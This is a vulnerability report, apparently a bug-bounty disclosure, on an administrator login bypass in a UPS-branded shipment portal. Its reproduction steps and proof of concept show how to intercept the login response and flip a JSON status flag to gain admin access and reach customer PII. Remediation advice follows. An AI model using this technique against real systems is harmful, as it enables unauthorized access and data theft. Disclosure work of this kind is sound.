## Title
UPS Shipment Administration Portal - Administrator Authentication Bypass via Response Manipulation

## Description
**Affected URL:** https://adminpanel.pwnedbox.site/?action=login (initiated from https://adminpanel.pwnedbox.site/)

A broken authentication / client-side trust vulnerability exists in the administrator login flow on `adminpanel.pwnedbox.site`. When a user submits credentials to `POST /?action=login`, the server returns a JSON response containing `"status": false` and `"errorMessage": "Username and Password does not match."` for invalid login attempts, and the frontend relies solely on this boolean flag in the HTTP response to grant access to the admin dashboard without validating a server-side session. By intercepting the HTTP response and changing `"status": false` to `"status": true`, an unauthenticated attacker can bypass login authentication completely and gain full administrative access.

## Steps to Reproduce
1. Navigate to `https://adminpanel.pwnedbox.site/` and enter `admin` with any invalid password (e.g., `123456`) into the **Admin Portal** login form.
2. Submit the form and intercept the server response to `POST /?action=login` in a proxy tool (e.g., Burp Suite).
3. Modify the JSON response body from `{"status":false,"errorMessage":"Username and Password does not match."}` to `{"status":true}` and forward the response to the browser.
4. Observe that the application grants immediate access to the authenticated **Admin Panel** dashboard as `Administrator`.

## POC (Proof of Concept)
**Target Endpoint:** `https://adminpanel.pwnedbox.site/?action=login`

**HTTP Request:**
```http
POST /?action=login HTTP/2
Host: adminpanel.pwnedbox.site
Content-Type: application/json
Content-Length: 40

{
    "UserName":"admin",
    "Password":"123456"
}
```

**Original HTTP Response:**
```json
{
    "status": false,
    "errorMessage": "Username and Password does not match."
}
```

**Manipulated HTTP Response:**
```json
{
    "status": true
}
```

**Visual Evidence:**
- UPS Admin Portal login screen (`adminpanel.pwnedbox.site`) submitting invalid credentials (`admin` / `123456`).
  <img width="1911" height="930" alt="Screenshot 2026-12-01 053722" src="https://github.com/user-attachments/assets/81f033bf-99ee-4c6d-ab32-4d8b72106d6a" /><br><br>

- Proxy capture showing the original `200 OK` JSON response (`"status":false`) and the manipulated response (`"status":true`).
  <img width="1486" height="551" alt="Screenshot 2026-12-01 053742" src="https://github.com/user-attachments/assets/f11f1072-eb19-4a15-8b7d-99b3bb13437c" /><br>
  <img width="1488" height="546" alt="Screenshot 2026-12-01 053814" src="https://github.com/user-attachments/assets/39fa15e4-d6a6-443c-8ed3-40bfe158ae78" /><br><br>


- Authenticated UPS Shipment Administration Portal dashboard confirming unauthorized `Administrator` access with full visibility into shipment reports, customer PII records (`4,812` records exposed), and destructive shipment deletion controls.
  <img width="1901" height="856" alt="Screenshot 2026-12-01 053842" src="https://github.com/user-attachments/assets/4de31c2a-4dee-4495-9a29-1f84f130886d" /><br>


## Impact
Because administrator authentication relies on a client-side boolean response value rather than server-side session enforcement:
- **Complete Administrator Authentication Bypass:** Any unauthenticated attacker can bypass the login portal without valid credentials and gain full `Administrator` access.
- **Sensitive Customer PII Exposure & Data Manipulation:** Attackers gain unrestricted access to `4,812` customer PII records, `1,066` shipment reports, pickup/return addresses, and the ability to delete or alter active shipments and returns.

## Remediation
1. **Enforce Server-Side Session Authentication:** Validate credentials strictly on the backend and issue a cryptographically signed session cookie (`Set-Cookie` with `HttpOnly`, `Secure`, and `SameSite=Strict`) only after database password verification succeeds.
2. **Never Trust Client-Side Response Flags:** Authorize access to administrative views (`Dashboard`, `Shipments`, `Reports`, `Process Return`, `Users`, `Settings`) and backend APIs exclusively via server-side session checks rather than frontend JSON flags (`"status":true`).
3. **Implement Login Rate Limiting & Account Lockout:** Add brute-force protections and progressive delays on `POST /?action=login` to prevent automated credential guessing.
